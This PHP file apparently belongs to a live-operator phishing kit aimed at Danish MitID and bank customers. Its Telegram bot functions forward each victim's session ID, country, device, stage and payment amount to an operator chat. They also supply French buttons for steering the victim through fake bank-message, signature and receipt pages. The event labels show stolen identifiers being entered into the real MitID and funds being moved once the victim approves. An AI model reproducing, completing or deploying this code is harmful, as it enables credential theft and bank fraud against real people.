<?php
declare(strict_types=1);

function tg_call(string $method, array $params = []): ?array
{
    if (!TG_ENABLED || str_contains(BOT_TOKEN, '<<<')) { return null; }
    $ch = curl_init('https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => TG_TIMEOUT,
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query($params),
    ]);
    $res  = curl_exec($ch);
    $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
    curl_close($ch);
    if (!is_string($res) || $code !== 200) {
        log_event('tg_error', ['method' => $method, 'code' => $code]);
        return null;
    }
    $json = json_decode($res, true);
    if (!is_array($json) || ($json['ok'] ?? false) !== true) {
        log_event('tg_error', ['method' => $method, 'msg' => substr($res, 0, 250)]);
        return null;
    }
    $result = $json['result'] ?? [];
    return is_array($result) ? $result : [];
}

function tg_raw(string $html, ?string $markup = null): void
{
    if (str_contains(CHAT_ID, '<<<')) { return; }
    $p = [
        'chat_id' => CHAT_ID, 'text' => $html,
        'parse_mode' => 'HTML', 'disable_web_page_preview' => 'true',
    ];
    if ($markup !== null) { $p['reply_markup'] = $markup; }
    tg_call('sendMessage', $p);
}

function tg_header(array $s, string $title): string
{
    return '<b>' . $title . '</b>'
        . "\n👤 <code>" . e(substr((string) ($s['id'] ?? ''), 0, 8)) . '</code>'
        . "\n🌍 " . e((string) ($s['country'] ?? '?')) . ' · ' . e((string) ($s['device'] ?? '?'))
        . "\n🕒 " . e(dk_time((string) ($s['last_seen'] ?? '')))
        . "\n📍 " . e(stage_fr((string) ($s['stage'] ?? '')))
        . "\n💶 " . e((string) ($s['amount'] ?? '')) . ' ' . CURRENCY;
}

function tg_btn(string $label, string $action, string $arg, string $short): array
{
    return ['text' => $label, 'callback_data' => $action . ':' . $arg . ':' . $short];
}

function tg_buttons(array $s, string $type): ?string
{
    $short = substr((string) ($s['id'] ?? ''), 0, 8);
    if ($short === '') { return null; }

    $rows = match ($type) {
        'id_entered' => [
            [tg_btn('➡️ Envoyer à l\'attente', 'nav', 'wait', $short)],
            [tg_btn('📄 Message bancaire', 'nav', 'bank', $short)],
        ],
        'app_push' => [
            [tg_btn('📄 Message bancaire', 'nav', 'bank', $short)],
            [tg_btn('✍️ Passer à la signature', 'nav', 'confirm', $short)],
        ],
        'bank_view' => [
            [tg_btn('✍️ Passer à la signature', 'nav', 'confirm', $short)],
            [tg_btn('🧾 Reçu', 'nav', 'receipt', $short)],
        ],
        'approved' => [
            [tg_btn('🧾 Reçu', 'nav', 'receipt', $short)],
            [tg_btn('✅ Terminé', 'nav', 'done', $short)],
        ],
        'transfer' => [[tg_btn('✅ Terminé', 'nav', 'done', $short)]],
        default    => [[tg_btn('📄 Message bancaire', 'nav', 'bank', $short)]],
    };

    $rows[] = [
        tg_btn('👍 Approuver', 'toggle', 'approved', $short),
        tg_btn('✅ Virement fait', 'toggle', 'transferred', $short),
    ];
    $rows[] = [tg_btn('🔄 Rafraîchir', 'refresh', '-', $short)];

    $json = json_encode(['inline_keyboard' => $rows], JSON_UNESCAPED_UNICODE);
    return is_string($json) ? $json : null;
}

function tg_event(array $s, string $type, array $ctx = []): void
{
    $title = match ($type) {
        'id_entered' => '🆔 Identifiant reçu — saisissez-le dans MitID',
        'app_push'   => '📲 Demande d\'approbation envoyée',
        'push_again' => '🔁 Nouvelle demande envoyée',
        'approved'   => '👍 Approuvé dans l\'application',
        'transfer'   => '💰 Signé — fonds déplacés',
        'bank_view'  => '📄 Message bancaire ouvert',
        'error'      => '⚠️ Erreur',
        default      => 'ℹ️ ' . $type,
    };
    $msg = tg_header($s, $title);
    foreach ($ctx as $k => $v) {
        $msg .= "\n• <i>" . e((string) $k) . '</i> : <code>' . e((string) $v) . '</code>';
    }
    tg_raw($msg, tg_buttons($s, $type));
}

function tg_find(string $short): ?array
{
    $short = strtolower(trim($short));
    if (preg_match('/^[a-f0-9]{4,32}$/', $short) !== 1) { return null; }
    foreach (sess_all() as $s) {
        if (str_starts_with((string) $s['id'], $short)) { return $s; }
    }
    return null;
}